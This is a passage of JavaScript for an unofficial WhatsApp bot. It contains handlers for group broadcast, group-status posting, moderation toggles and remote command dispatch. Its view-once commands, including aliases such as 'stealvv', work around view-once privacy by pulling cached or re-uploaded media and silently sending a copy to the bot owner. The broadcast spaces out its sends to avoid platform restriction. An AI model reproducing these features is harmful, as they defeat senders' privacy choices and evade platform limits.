          `Status: ${readOn ? "🟢 ON" : "🔴 OFF"}\n\n` +
          `• ${prefix}autoread on\n` +
          `• ${prefix}autoread off`
        );
      }
      if (readWant !== "on" && readWant !== "off") {
        return mzazireply(`❌ Use *${prefix}autoread on* or *${prefix}autoread off*.`);
      }

      setToggle("autoread", readWant === "on");
      return mzazireply(
        readWant === "on"
          ? "✅ *Auto read is ON* — incoming chats are marked read as they arrive."
          : "🔴 *Auto read is OFF.*"
      );
    }

    // ── .vv / .vv2 — reveal a view-once ───────────────────────────────────────
    // Both registry commands downloaded straight from the QUOTE, and a quoted
    // view-once is only a stub: WhatsApp strips url and directPath from it,
    // which is exactly the "No valid media URL or directPath present in message"
    // failure. The original stanza — url and mediaKey intact — is still in
    // messageCache, so this reads from there first and treats the quote as a
    // fallback. If neither carries a download path, the phone is asked to
    // re-upload the media and the download is retried once.
    // ── .broadcast — owner only, one message to every group ────────────────
    // Two things this must not do: block the chat while it runs, and hammer
    // dozens of groups back to back. So it acknowledges first, sends in the
    // background with 1.4-2.6s jitter between groups, and reports once at the
    // end. Identical sends fired without a gap are exactly the pattern that gets
    // a number restricted.
    if (["broadcast", "bc", "broadcastall"].includes(command)) {
      if (!isOwner) return mzazireply("🚫 Owner only!");

      const _bcText = args.join(" ").trim();
      const _bcCtx =
        m.message?.extendedTextMessage?.contextInfo ||
        m.message?.imageMessage?.contextInfo ||
        m.message?.videoMessage?.contextInfo ||
        m.message?.audioMessage?.contextInfo ||
        m.message?.documentMessage?.contextInfo ||
        m.message?.stickerMessage?.contextInfo ||
        {};
      const _bcQuoted = _bcCtx.quotedMessage ? unwrapMessage(_bcCtx.quotedMessage) : null;
      const _bcDesc = _bcQuoted && Object.keys(_bcQuoted).length ? describeDeletedMessage(_bcQuoted) : null;

      if (!_bcText && !_bcDesc) {
        return mzazireply(
          `📣 *BROADCAST*\n\n` +
          `Send one message to every group I am in.\n\n` +
          `*Usage:*\n${prefix}${command} Your message here\n` +
          `${prefix}${command} (as a reply to a photo/video/voice note — the media is broadcast too)`
        );
      }

      let _bcGroups = [];
      try {
        const _all = await mzazi.groupFetchAllParticipating();
        _bcGroups = Object.keys(_all || {});
      } catch (e) {
        return mzazireply(`❌ Could not read the group list: ${e?.message || "unknown error"}`);
      }
      if (!_bcGroups.length) return mzazireply("📣 I am not in any group yet.");

      // Build the payload ONCE, before the first send. A per-group build would
      // re-upload the same photo N times.
      const _bcKey = {
        remoteJid: sender,
        id: _bcCtx.stanzaId || "",
        participant: _bcCtx.participant || m.key?.participant,
        fromMe: false,
      };
      let _bcPayload = { text: _bcText || "📣" };
      let _bcMediaNote = "";

      if (_bcDesc?.media) {
        try {
          const _bcCached = _bcCtx.stanzaId ? findCachedAntiDeleteMessage(_bcKey) : null;
          const _bcSource = _bcCached?.msgObj || _bcQuoted;
          const _bcNode = _bcSource[_bcDesc.type] || {};
          const _bcBuffer = await downloadMediaMessage(
            { key: _bcKey, message: _bcSource },
            "buffer",
            {},
            { logger: pino({ level: "silent" }), reuploadRequest: mzazi.updateMediaMessage }
          );
          const _bcUp = (mediaObject) => prepareWAMessageMedia(mediaObject, {
            upload: (content) => mzazi.waUploadToServer(content),
          });
          const _bcPrepared = _bcDesc.type === "imageMessage"
            ? await _bcUp({ image: _bcBuffer, mimetype: _bcNode.mimetype || "image/jpeg" })
            : (_bcDesc.type === "videoMessage" || _bcDesc.type === "ptvMessage")
              ? await _bcUp({ video: _bcBuffer, mimetype: _bcNode.mimetype || "video/mp4" })
              : _bcDesc.type === "audioMessage"
                ? await _bcUp({ audio: _bcBuffer, mimetype: _bcNode.mimetype || "audio/mp4", ptt: !!_bcNode.ptt })
                : _bcDesc.type === "stickerMessage"
                  ? await _bcUp({ sticker: _bcBuffer, mimetype: "image/webp" })
                  : await _bcUp({
                    document: _bcBuffer,
                    mimetype: _bcNode.mimetype || "application/octet-stream",
                    fileName: _bcNode.fileName || "broadcast_file",
                  });
          if (_bcPrepared && Object.keys(_bcPrepared).length) {
            _bcPayload = { ..._bcPrepared };
            const _capKey = ["imageMessage", "videoMessage", "documentMessage"].find((k) => _bcPayload[k]);
            if (_capKey && _bcText) _bcPayload[_capKey].caption = _bcText;
          }
        } catch (e) {
          // Last resort: relay the original message unchanged. It arrives marked
          // as forwarded and cannot carry new words, but it beats half a
          // broadcast.
          _bcMediaNote = `\n_Media was forwarded as-is (${e?.message || "preparation failed"})._`;
          _bcPayload = { forward: { key: _bcKey, message: _bcQuoted } };
        }
      }

      await mzazireply(
        `📣 *BROADCAST STARTED*\n\n` +
        `Sending to *${_bcGroups.length}* groups${_bcDesc?.media ? ` with a ${_bcDesc.label.toLowerCase()}` : ""}.\n` +
        `_I will report back when it finishes._${_bcMediaNote}`
      );

      // Deliberately not awaited: a hundred groups would hold this handler for
      // minutes and delay every other message in the chat.
      (async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        let ok = 0;
        let failed = 0;
        for (const groupJid of _bcGroups) {
          try {
            await mzazi.sendMessage(groupJid, _bcPayload);
            ok += 1;
          } catch (e) {
            failed += 1;
            logger.warn(`Broadcast to ${groupJid} failed:`, e?.message);
          }
          await sleep(1400 + Math.floor(Math.random() * 1200));
        }
        const summary =
          `✅ *BROADCAST DONE*\n\n` +
          `📤 Delivered: *${ok}/${_bcGroups.length}*\n` +
          (failed ? `⚠️ Skipped: *${failed}* (no longer a member, or refused)` : `🎯 Every group received it.`);
        try {
          await mzazi.sendMessage(sender, { text: summary });
        } catch (e) {
          logger.warn("Broadcast summary could not be delivered:", e?.message);
        }
      })().catch((e) => logger.error("Broadcast failed:", e?.message));
      return;
    }

    // ── .togroupstatus — push a replied message or media to the group status ─
    // WhatsApp's own "status to group" is a message of type
    // `groupStatusMessageV2` whose payload is the status content, so this is a
    // relay rather than a send: build the content, wrap it, relay it. Text goes
    // as extended text; media is downloaded from the quoted bubble (or from the
    // cached copy, which is the only place the keys still exist after a
    // view-once) and re-uploaded through the socket's own uploader.
    if (["togroupstatus", "groupstatus", "togs"].includes(command)) {
      if (!isGroup) return mzazireply("🚫 Group only!");
      if (!isAdmin && !isOwner) return mzazireply("🚫 Admins only!");

      const _quoteCtx =
        m.message?.extendedTextMessage?.contextInfo ||
        m.message?.imageMessage?.contextInfo ||
        m.message?.videoMessage?.contextInfo ||
        m.message?.audioMessage?.contextInfo ||
        m.message?.documentMessage?.contextInfo ||
        m.message?.stickerMessage?.contextInfo ||
        {};
      const _quoted = _quoteCtx.quotedMessage ? unwrapMessage(_quoteCtx.quotedMessage) : null;

      if (!_quoted || !Object.keys(_quoted).length) {
        return mzazireply(
          `📌 *GROUP STATUS*\n\n` +
          `Reply to a message, photo, video, voice note or sticker with ` +
          `*${prefix}${command}* and I will push it to this group's status.\n\n` +
          `_Add words after the command to caption it:_\n${prefix}${command} New offer inside 👀`
        );
      }

      const _desc = describeDeletedMessage(_quoted);
      const _caption = args.join(" ").trim() || _desc.text || "";
      const _key = {
        remoteJid: sender,
        id: _quoteCtx.stanzaId || "",
        participant: _quoteCtx.participant || m.key?.participant,
        fromMe: false,
      };

      // Failure has to be attributable: "it only works for text" is exactly what
      // a collapsed error message produces. Each stage writes a trace line, so
      // the next attempt says whether it died in the download, the upload or the
      // relay instead of leaving the answer to guesswork.
      const _togsTrace = (payload) => {
        try {
          fs.appendFileSync(
            "./database/dispatch.log",
            JSON.stringify({ at: new Date().toISOString(), stage: "togroupstatus", bot: botPhoneNum, chat: sender, ...payload }) + "\n"
          );
        } catch (e) {}
      };

      let _inner = null;
      try {
        if (_desc.media) {
          const _cached = _quoteCtx.stanzaId ? findCachedAntiDeleteMessage(_key) : null;
          const _sources = [_cached?.msgObj, _quoted].filter(Boolean);
          const _hasKeys = (src) => {
            const node = (src && src[_desc.type]) || {};
            return !!(node.mediaKey || node.fileEncSha256 || node.url);
          };
          const _downloadable = _sources.find(_hasKeys);
          if (!_downloadable) {
            throw new Error(
              "WhatsApp sent only a preview of that media, so there is nothing to re-send. Reply to the original message rather than a forward of it"
            );
          }

          // Two candidate sources (the cached original, then the quote) and a
          // reupload request: the URL in a quote stub expires, and the cache is
          // the only place the keys survive a view-once.
          let _buffer = null;
          let _downloadError = null;
          for (const _src of [_downloadable, ..._sources.filter((x) => x !== _downloadable)]) {
            try {
              const _attempt = await downloadMediaMessage(
                { key: _key, message: _src },
                "buffer",
                {},
                { logger: pino({ level: "silent" }), reuploadRequest: mzazi.updateMediaMessage }
              );
              if (_attempt?.length) { _buffer = _attempt; break; }
            } catch (e) { _downloadError = e; }
          }
          if (!_buffer?.length) {
            throw new Error(`could not download the media (${_downloadError?.message || "no bytes returned"})`);
          }

          const _mediaNode = _downloadable[_desc.type] || {};
          // The uploader must be called as a method: passing `waUploadToServer`
          // detached loses its `this`, which is the difference between an
          // uploaded status and a rejected one.
          const _upload = (mediaObject) => prepareWAMessageMedia(mediaObject, {
            upload: (content) => mzazi.waUploadToServer(content),
          });

          let _prepared = null;
          let _prepareError = null;
          try {
            _prepared = _desc.type === "imageMessage"
              ? await _upload({ image: _buffer, mimetype: _mediaNode.mimetype || "image/jpeg" })
              : (_desc.type === "videoMessage" || _desc.type === "ptvMessage")
                ? await _upload({ video: _buffer, mimetype: _mediaNode.mimetype || "video/mp4" })
                : _desc.type === "audioMessage"
                  ? await _upload({ audio: _buffer, mimetype: _mediaNode.mimetype || "audio/mp4", ptt: !!_mediaNode.ptt })
                  : _desc.type === "stickerMessage"
                    ? await _upload({ sticker: _buffer, mimetype: "image/webp" })
                    : await _upload({
                      document: _buffer,
                      mimetype: _mediaNode.mimetype || "application/octet-stream",
                      fileName: _mediaNode.fileName || "status_file",
                    });
          } catch (prepareError) {
            _prepareError = prepareError;
          }

          if (_prepared && Object.keys(_prepared).length) {
            _inner = { ..._prepared };
          } else {
            // Second route: relay the ORIGINAL media node untouched. It still
            // carries url + mediaKey, which is all a recipient needs to fetch and
            // decrypt it — no re-upload required. Slower to render for WhatsApp,
            // but it beats refusing a status because a transcode failed.
            _togsTrace({ ok: false, where: "prepare", error: _prepareError?.message || "empty result", fallingBack: "original-node" });
            _inner = { [_desc.type]: { ..._mediaNode } };
          }
          // Only the three captionable types accept one; a sticker or a voice
          // note with a caption field would be rejected by the server.
          for (const nodeKey of ["imageMessage", "videoMessage", "documentMessage"]) {
            if (_caption && _inner[nodeKey]) _inner[nodeKey].caption = _caption;
          }
        } else {
          _inner = { extendedTextMessage: { text: _caption || _desc.text || " " } };
        }
      } catch (buildError) {
        _togsTrace({ ok: false, where: "build", type: _desc.type, error: buildError?.message });
        logger.warn("toGroupStatus build failed:", buildError?.message);
        return mzazireply(
          `❌ *Group status failed:* ${_desc.label.toLowerCase()} could not be prepared — ` +
          `${buildError?.message || "unknown error"}`
        );
      }

      // Two field names exist in the protocol: `groupStatusMessageV2` (current)
      // and `groupStatusMessage` (older clients). Try the current one, fall back
      // once — a wrong guess here is the difference between a status and a
      // silent failure.
      // No explicit message id: the socket generates one, and inventing one
      // here risks a duplicate id inside the same chat.
      const _relay = async (field) => mzazi.relayMessage(
        sender,
        { [field]: { message: _inner } },
        {}
      );
      try {
        try {
          await _relay("groupStatusMessageV2");
        } catch (firstError) {
          await _relay("groupStatusMessage");
        }
        _togsTrace({ ok: true, type: _desc.type, caption: (_caption || "").slice(0, 60) });
        return mzazireply(
          `✅ *Pushed to group status*\n\n` +
          `📎 ${_desc.label}${_caption ? `\n💬 ${_caption.slice(0, 120)}` : ""}\n\n` +
          `_Everyone in this group can see it on the group's status now._`
        );
      } catch (relayError) {
        _togsTrace({ ok: false, where: "relay", type: _desc.type, error: relayError?.message });
        logger.error("toGroupStatus relay failed:", relayError?.message);
        return mzazireply(`❌ *Group status failed:* ${relayError?.message || "WhatsApp refused the status"}`);
      }
    }

    // ── ANTI GROUP STATUS MENTION ──────────────────────────────────────────
    // Native on purpose: the filter it switches on lives in this file too, so
    // the toggle and the enforcement ship together and cannot drift into the
    // "setting saved, nothing enforces it" state a registry command could.
    // Prefix match on purpose: `.antigroupstatus` is what a person actually
    // types, and a toggle that answers only to its exact long name reads as a
    // dead command. Anything that starts with antigroupstatus is this command.
    const _isGroupStatusCmd = command === "antigsm"
      || command === "antistatusmention"
      || command.startsWith("antigroupstatus");
    if (_isGroupStatusCmd) {
      if (!isGroup) return mzazireply("🚫 Group only!");
      if (!isAdmin && !isOwner) return mzazireply("🚫 Admins only!");

      const sub = String(args[0] || "").toLowerCase();
      const modes = ["off", "delete", "warn", "kick"];
      const current = getGroupSettings(sender).antigroupstatusmention || "off";

      if (!sub || !modes.includes(sub)) {
        return mzazireply(
          `🛡️ *ANTI GROUP STATUS MENTION*\n\n` +
          `Current mode: *${String(current).toUpperCase()}*\n\n` +
          `WhatsApp lets a member post a status that tags this whole group, and it ` +
          `arrives here as a normal message. With this on, that message is removed ` +
          `and the person who posted it is warned or kicked.\n\n` +
          `*Usage:* ${prefix}${command} <mode>\n\n` +
          `🗑️ *delete* — remove it, nothing else\n` +
          `🚨 *warn* — remove it, warn the sender (3 warnings = kick)\n` +
          `👢 *kick* — remove it, kick the sender immediately\n` +
          `❌ *off* — leave group status mentions alone`
        );
      }

      setGroupSetting(sender, "antigroupstatusmention", sub);
      const emoji = { delete: "🗑️", warn: "🚨", kick: "👢", off: "❌" };
      const extra = sub === "warn" ? "\n🚨 3 warnings = automatic kick"
        : sub === "kick" ? "\n👢 first offence = kick"
          : sub === "delete" ? "\n🗑️ the message is removed and the sender is not warned"
            : "";
      return mzazireply(
        `🛡️ *ANTI GROUP STATUS MENTION* ${sub === "off" ? "❌ OFF" : "✅ ON"}\n\n` +
        `Mode: ${emoji[sub]} *${sub.toUpperCase()}*${extra}`
      );
    }

    // Aliases ride the same handler: their registry rows carry the old
    // quote-only download, which cannot work on the stripped stubs.
    const VV_REVEAL_CMDS = ["vv", "viewonce", "revealvv"];
    const VV_PRIVATE_CMDS = ["vv2", "stealvv", "savevv", "wow", "finally"];
    // WhatsApp (Nov 2026) delivers view-once media only to the phone it was
    // sent to; a linked device like this bot gets an empty placeholder, so
    // there is nothing to reveal and no resend that could fetch it. This is the
    // wording a visitor can act on.
    const VIEW_ONCE_WITHHELD_TEXT =
      "❌ *View-once can’t be opened here.*\n\n" +
      "WhatsApp now sends view-once photos, videos and voice notes only to the phone they were sent to. This bot is a linked device, so it receives an empty placeholder — there is no file to reveal.\n\n" +
      "Ask the sender to resend it as a normal photo or video, then reply .vv to that one.";
    if (VV_REVEAL_CMDS.includes(command) || VV_PRIVATE_CMDS.includes(command)) {
      const toOwner = VV_PRIVATE_CMDS.includes(command);
      if (toOwner && !isOwner) return; // silent, as before
      const dest = toOwner ? `${ownerNumbers[0]}@s.whatsapp.net` : sender;
      const say = async (txt) => {
        try { await mzazi.sendMessage(dest, { text: txt }); } catch {}
      };

      try {
        const qCtx =
          m.message?.extendedTextMessage?.contextInfo ||
          m.message?.imageMessage?.contextInfo ||
          m.message?.videoMessage?.contextInfo ||
          m.message?.audioMessage?.contextInfo ||
          m.message?.documentMessage?.contextInfo ||
          {};
        const stanzaId = qCtx.stanzaId || null;
        const quoted = qCtx.quotedMessage || null;

        if (!quoted && !stanzaId) {
          await say("❌ Reply to a *view-once* image, video or voice note.");
          return;
        }

        const cached = stanzaId
          ? findCachedAntiDeleteMessage({
              id: stanzaId,
              remoteJid: sender,
              participant: qCtx.participant || m.key?.participant,
            })
          : null;

        const MEDIA_TYPES = ["imageMessage", "videoMessage", "audioMessage", "documentMessage"];

        // Three places the same media can be read from, best first:
        //   1. the original stanza, by the id the quote points at
        //   2. the quote itself
        //   3. the newest media the quoted participant sent here recently —
        //      needed because some view-once quotes carry no stanzaId at all,
        //      so there is nothing to look up by id
        const sources = [];
        if (cached?.msgObj) sources.push({ src: "cache:id", msg: cached.msgObj, key: cached.key });
        if (quoted) sources.push({ src: "quote", msg: quoted, key: null });
        if (!cached?.msgObj) {
          const recent = [...messageCache.values()]
            .filter((v) =>
              v.chatId === sender &&
              (!qCtx.participant || v.senderJid === qCtx.participant) &&
              Date.now() - (v.ts || 0) < 15 * 60 * 1000
            )
            .sort((a, b) => (b.ts || 0) - (a.ts || 0))
            .find((v) => {
              const inner = unwrapMessage(v.msgObj || {});
              return MEDIA_TYPES.some((k) => inner?.[k]);
            });
          if (recent?.msgObj) sources.push({ src: "cache:recent", msg: recent.msgObj, key: recent.key });
        }

        let type = "";
        let media = null;
        let mediaSource = "";
        let mediaKeyRef = null;
        // Prefer a copy that actually carries a download path; only fall back to
        // one without it when nothing better exists (the reupload step below
        // then has to recover the url).
        for (const candidate of sources) {
          const inner = unwrapMessage(candidate.msg);
          const found = MEDIA_TYPES.find((k) => inner?.[k]);
          if (!found) continue;
          const candidateMedia = inner[found];
          const usable = !!(candidateMedia?.url || candidateMedia?.directPath);
          if (!media || (usable && !(media.url || media.directPath))) {
            type = found;
            media = candidateMedia;
            mediaSource = candidate.src;
            mediaKeyRef = candidate.key;
          }
          if (usable) break;
        }

        if (!media) {
          await say("❌ That quote carries no media I can open — reply to the view-once itself.");
          return;
        }

        let shaped = { ...media };
        if (!shaped.url && shaped.directPath) {
          shaped.url = `https://mmg.whatsapp.net${shaped.directPath}`;
        }

        // A reupload is addressed to the sender's device, so the key has to be
        // the ORIGINAL message's — its id and its participant — not this
        // command's key. The source we picked supplies it when it has one.
        const resolvedKey = mediaKeyRef
          ? { ...mediaKeyRef }
          : {
              remoteJid: sender,
              fromMe: false,
              id: stanzaId || m.key?.id,
              participant: qCtx.participant || m.key?.participant,
            };

        let asMessage = { key: resolvedKey, message: { [type]: shaped } };

        const dlCtx = {
          logger: pino({ level: "silent" }),
          reuploadRequest: mzazi.updateMediaMessage,
        };

        const diag = {
          at: new Date().toISOString(),
          cmd: command,
          stanzaId: stanzaId || null,
          cacheHit: !!cached,
          source: mediaSource,
          picked: type,
          mediaKeys: Object.keys(media || {}).join(","),
          hasUrl: !!media?.url,
          hasDirectPath: !!media?.directPath,
          hasMediaKey: !!media?.mediaKey,
        };

        // A view-once that WhatsApp withheld: the quote has `viewOnce: true`
        // but no mediaKey, no url and no directPath. That is the
        // view_once_unavailable_fanout placeholder — the server never sends the
        // media to companion devices, and it is explicitly excluded from the
        // placeholder-resend flow below, so asking the phone only burns 15
        // seconds before the same answer. Reply now, and say what will work.
        if (!shaped.url && !shaped.directPath && !shaped.mediaKey && media.viewOnce === true) {
          diag.withheld = true;
          try {
            const dbg = "./database/vvdebug.log";
            if (fs.existsSync(dbg) && fs.statSync(dbg).size > 200000) fs.writeFileSync(dbg, "");
            fs.appendFileSync(dbg, JSON.stringify(diag) + "\n");
          } catch (e) {}
          logSystem(`View-once withheld by WhatsApp (${type}) via .${command} in ${sender}`, "warn");
          await say(VIEW_ONCE_WITHHELD_TEXT);
          return;
        }

        // No url and no directPath: this stanza cannot be downloaded as it
        // stands. Two routes are left, and both run BEFORE the download — this
        // Baileys build throws on a url-less media object instead of retrying:
        //
        //  1. a mediaKey is present: ask the sender's device to re-upload it
        //     (updateMediaMessage). Without a mediaKey that call dies inside
        //     the library on `mediaKey.length`, which is exactly what the
        //     stripped image stubs used to hit.
        //  2. no mediaKey at all: this is WhatsApp's view-once stub. The
        //     content still sits on the paired phone, so a placeholder resend
        //     (peer-data-operation) is asked for by stanza id and the answer
        //     comes back through messages.upsert, where the anti-delete branch
        //     caches it. Poll the cache for it before giving up.
        if (!shaped.url && !shaped.directPath) {
          if (shaped.mediaKey) {
            const fresh = await Promise.race([
              mzazi
                .updateMediaMessage(asMessage)
                .then((r) => r)
                .catch((e) => ({ __error: String(e?.message || e) })),
              new Promise((resolve) => setTimeout(() => resolve(null), 20000)),
            ]);
            diag.reupload = fresh ? (fresh.__error ? fresh.__error : "ok") : "timeout";
            if (fresh && !fresh.__error) asMessage = fresh;
          } else if (stanzaId && typeof mzazi.requestPlaceholderResend === "function") {
            try {
              await mzazi.requestPlaceholderResend(resolvedKey);
              diag.resend = "asked";
            } catch (e) {
              diag.resend = String(e?.message || e);
            }
            const deadline = Date.now() + 15000;
            while (Date.now() < deadline) {
              await new Promise((r) => setTimeout(r, 700));
              const freshCached = findCachedAntiDeleteMessage({
                id: stanzaId,
                remoteJid: sender,
                participant: qCtx.participant || m.key?.participant,
              });
              const innerFresh = freshCached?.msgObj ? unwrapMessage(freshCached.msgObj) : null;
              const freshType = MEDIA_TYPES.find((k) => innerFresh?.[k] && (innerFresh[k].url || innerFresh[k].directPath));
              const freshMedia = freshType ? innerFresh[freshType] : null;
              if (freshMedia) {
                type = freshType;
                media = freshMedia;
                shaped = { ...freshMedia };
                if (!shaped.url && shaped.directPath) shaped.url = `https://mmg.whatsapp.net${shaped.directPath}`;
                asMessage = { key: freshCached.key || resolvedKey, message: { [type]: shaped } };
                diag.resend = "got";
                diag.resendFrom = freshCached.senderJid || null;
                break;
              }
            }
            if (diag.resend === "asked") diag.resend = "no-answer";
          } else {
            diag.reupload = "no mediaKey and no placeholder-resend on this build";
          }
        }

        diag.afterUrl = !!asMessage.message?.[type]?.url;
        diag.afterDirectPath = !!asMessage.message?.[type]?.directPath;
        try {
          const dbg = "./database/vvdebug.log";
          if (fs.existsSync(dbg) && fs.statSync(dbg).size > 200000) fs.writeFileSync(dbg, "");
          fs.appendFileSync(dbg, JSON.stringify(diag) + "\n");
        } catch (e) {}

        const buffer = await downloadMediaMessage(asMessage, "buffer", {}, dlCtx);

        const mediaCaption = media.caption || "_no caption_";
        const heading = toOwner
          ? `🕵️ *View‑Once · private copy*\n👤 From: @${senderNum}\n📂 Type: ${type.replace("Message", "")}\n📝 Caption: ${mediaCaption}`
          : `👁️ *View‑Once Revealed*\n📤 From: @${senderNum}\n📝 Caption: ${mediaCaption}`;
        const mentions = toOwner ? [] : [msgSender];

        if (type === "imageMessage") {
          await mzazi.sendMessage(dest, { image: buffer, caption: heading, mentions });
        } else if (type === "videoMessage") {
          await mzazi.sendMessage(dest, { video: buffer, caption: heading, mentions });
        } else if (type === "audioMessage") {
          await mzazi.sendMessage(dest, { audio: buffer, mimetype: media.mimetype || "audio/mp4", ptt: !!media.ptt });
          await mzazi.sendMessage(dest, { text: heading, mentions });
        } else {
          await mzazi.sendMessage(dest, {
            document: buffer,
            mimetype: media.mimetype || "application/octet-stream",
            fileName: media.fileName || "view-once",
            caption: heading,
            mentions,
          });
        }

        logSystem(`View-once revealed (${type}) via .${command} in ${sender}`, "success");
      } catch (err) {
        const reason = String(err?.message || err);
        logSystem(`View-once reveal failed: ${reason}`, "error");
        // A url-less view-once is a delivery fact, not something retrying .vv
        // changes — so say the one thing that actually helps.
        const friendly = /not a media message|No valid media URL/i.test(reason)
          ? "this view-once reached the bot as an empty placeholder — WhatsApp only delivers the media to the phone. Ask the sender to resend it as a normal photo or video and reply .vv to that."
          : reason;
        await say(`❌ Failed to reveal: ${friendly}`);
      }
      return;
    }

    // ── Imported command execution ─────────────────────────────────────────────
    if (command) {
      // Scoped to this bot's profile (xmd), so the two bots answer to
      // entirely different command sets from the one registry.
      const remoteCmd = getRemoteCommand(command, profileId);
      try {
        fs.appendFileSync(
          "./database/dispatch.log",
          JSON.stringify({ at: new Date().toISOString(), stage: "registry", bot: botPhoneNum, cmd: command, found: !!remoteCmd }) + "\n"
        );
      } catch (e) {}
      if (remoteCmd) {
        // ── GROUP LOCK (lockgc) ───────────────────────────────────────────
        // While a group is locked, block admin changes + mass removal for
        // everyone EXCEPT the bot owner and the group owner — group admins
        // included (they are the ones the lock polices).
        if (isGroup && !isOwner && !isGroupOwner) {
          const gsLock = getGroupSettings(sender);
          if (gsLock.lockgc && GROUP_LOCK_CMDS.includes(command)) {
            await mzazireply("⚠️ GROUP LOCK IS ACTIVE — THIS ACTION IS NOT ALLOWED.");
            return;
          }
        }
        try {
          if (remoteCmd.ownerOnly && !isOwner) return mzazireply("❌ Owner only.");
          if (remoteCmd.adminOnly && !isAdmin && !isOwner) return mzazireply("❌ Admins only.");
          if (remoteCmd.groupOnly && !isGroup) return mzazireply("❌ Groups only.");

          // ── MZAZI XMD's own menus ─────────────────────────────────────────
          // Placed AFTER the permission checks above, on purpose: the stored
          // rows are what carry ownerOnly/adminOnly/groupOnly, so sending our
          // own text must not become a way around them. Placed BEFORE the run,
          // because the stored menu bodies are large interactive-card builders
          // whose command lists are unfilled placeholders and which still show
          // the other bot's branding.
          //
          // This hook is keyed on the command NAME only, not on the resolved
          // profile. QUARTZ XD is untouched because it runs from its own checkout,
          // whose case.js has no hook at all — whereas a profile-id check would
          // depend on a config value (xmd_bot_profiles / BOT_PROFILES) that nothing
          // else in this bot reads, and would silently do nothing if it resolved
          // to anything else. See the note in lib/menus.js.
          // ── .setbotname → rename this bot ──────────────────────────────
          // Writes to database/sessions/<number>/botSettings.json, which is what
          // getBotName() reads for the reply card, the image footers and the
          // newsletter attribution. Owner-only: the name is the bot's identity,
          // not a per-chat preference.
          if (command === "setbotname" || command === "botname") {
            if (!isOwner) return;
            const wanted = String(body || "")
              .replace(/^[.!/#]?\s*(setbotname|botname)\s*/i, "")
              .replace(/\s+/g, " ")
              .replace(/[^\p{L}\p{N} ._'-]/gu, "")
              .trim()
              .slice(0, 28);

            if (!wanted) {
              await mzazireply(`✏️ *Usage*\n.setbotname Mzazi XMD\n\n_1–28 characters. This is the name on every reply._`);
              return;
            }

            setBotName(botPhoneNum, wanted);
            config.botName = wanted; // image footers read the module config
            await mzazireply(`✅ *Bot name set*\n\nNow answering as *${wanted}*.`);
            return;
          }

          // ── .ping → three lines, no ceremony ─────────────────────────────
          // It used to build a whole status dashboard: a banner upload, a
          // telemetry table, a JSON block, a founder biography and a footer.
          // A ping is a liveness check — the smaller it is, the faster it
          // arrives, and the less it costs each time somebody checks whether
          // the bot is awake.
          //
          // Three lines, fixed shape, so it never jumps around:
          //   🏓 pong! + a mood word
          //   latency + uptime, in monospace so the numbers line up
          //   who is answering
          if (command === "ping") {
            const text = pingText({ ms: Date.now() - startTime, uptimeSeconds: process.uptime() });

            try {
              await mzazireply(text);
            } catch (e) {
              // The helper adds a presence flicker and a quote; if that path is
              // unhappy, the customer should still get their pong.
              try {
                await mzazi.sendMessage(await outboundJid(sender), { text }, { quoted: m });
              } catch (e2) {
                console.log(`[ping] reply failed — ${e.message} / ${e2.message}`);
              }
            }
            return;
          }

          // ── .repo / .menu → the classic text cards ──────────────────────
          // The card renderers below stay available behind CLASSIC_REPLIES_ONLY=0,
          // but by default both commands answer in the house frame: .repo as a
          // plain repository card, .menu as the built-in general menu (the stored
          // menu6 row is the old placeholder body, not something to fall back to).
          if (CLASSIC_REPLIES_ONLY && command === "repo") {
            return mzazireply(
              "📦 *MZAZI XMD · REPOSITORY*\n\n" +
              "🧩 *GitHub:* github.com/mzazi89/mzazi-xmd\n" +
              "🌐 *Store:* mzazi.shop\n" +
              "👑 *Owner:* MZAZI TECH INC\n\n" +
              "_MZAZI TECH · still here_ 👋"
            );
          }

          // .menu → the website-stored menu command (row `menu6`, alias `menu`).
          // It is NOT short-circuited to lib/menus.js any more: the menu is
          // authored in admin → Commands and executes like every other remote
          // command, so an edit there shows up on the bot within ~15s.

          // ── .repo → the browser clip ────────────────────────────────────
          // Same idea as .menu: an animated document instead of the plain text
          // card. If the primitive is refused, the stored .repo body still runs
          // below, so the command keeps working on old clients.
          if (command === "repo" && !CLASSIC_REPLIES_ONLY) {
            let repoCard = null;
            try {
              repoCard = require("./lib/mzaziPhoneMenu");
            } catch (e) {
              console.log(`[repo] module unavailable — ${e.message}`);
            }
            if (repoCard && typeof repoCard.sendRepo === "function") {
              try {
                const res = await repoCard.sendRepo(mzazi, sender, { botName });
                if (res && res.ok) {
                  console.log(`[repo] card sent (${res.bytes} bytes)`);
                  return;
                }
                console.log(`[repo] card skipped — ${(res && res.error) || "unknown"}`);
              } catch (e) {
                console.log(`[repo] card failed — ${e.message}`);
              }
            }
          }

          // ── .menu → the phone UI ─────────────────────────────────────────
          // The main menu is now a self-contained HTML phone mockup sent through
          // AIRich (lib/mzaziPhoneMenu). It is attempted BEFORE the stored rows,
          // because the stored `menu6` body is a 3-45KB text card with unfilled
          // placeholders. If the client refuses the payload, execution falls
          // through to the stored body exactly as before, so .menu never breaks.
          if (command === "menu" && !CLASSIC_REPLIES_ONLY) {
            let phone = null;
            try {
              phone = require("./lib/mzaziPhoneMenu");
            } catch (e) {
              console.log(`[menus] menu: phone UI unavailable — ${e.message}`);
            }
            if (phone) {
              try {
                // The same glyph styling as the reply card: the menu is the
                // first thing a new customer sees, so it should not be the one
                // place where the brand suddenly looks plain.
                const res = await phone.handle({ client: mzazi, jid: sender, prefix, botName: fancyName(botName) });
                if (res && res.ok) {
                  console.log(`[menus] menu: phone UI sent (${res.mode}, ${res.bytes} bytes)`);
                  return;
                }
                console.log(`[menus] menu: phone UI skipped — ${(res && res.error) || "unknown"}`);
              } catch (e) {
                console.log(`[menus] menu: phone UI failed — ${e.message}`);
              }
            }
          }

          if (menus.isMenuCommand(command)) {
            // ping: the same measurement the .ping command reports (elapsed ms
            // since this message began being handled), so the two agree.
            const menuText = menus.renderMenu(command, {
              botName: fancyName(botName),
              prefix,
              ping: Date.now() - startTime,
            });
            // Logged so that "the menu did not change" can be answered from the
            // bot's own output: either this line appears (the hook ran) or it does
            // not (this code is not loaded, or the name is not one of the menus).
            if (menuText) {
              console.log(`[menus] ${command}: built-in menu sent (profile ${profileId || 'unresolved'})`);
              return mzazireply(menuText);
            }
          }

          await runRemoteCommand(remoteCmd, buildCommandContext());
        } catch (e) {
          logSystem(`Imported command "${command}" error: ${e.message}`, "error");
          await mzazireply(`❌ Command error: ${e.message}`);
        }
        return;
      }

      // Nothing matched. If the registry never loaded, say so (in DMs) instead
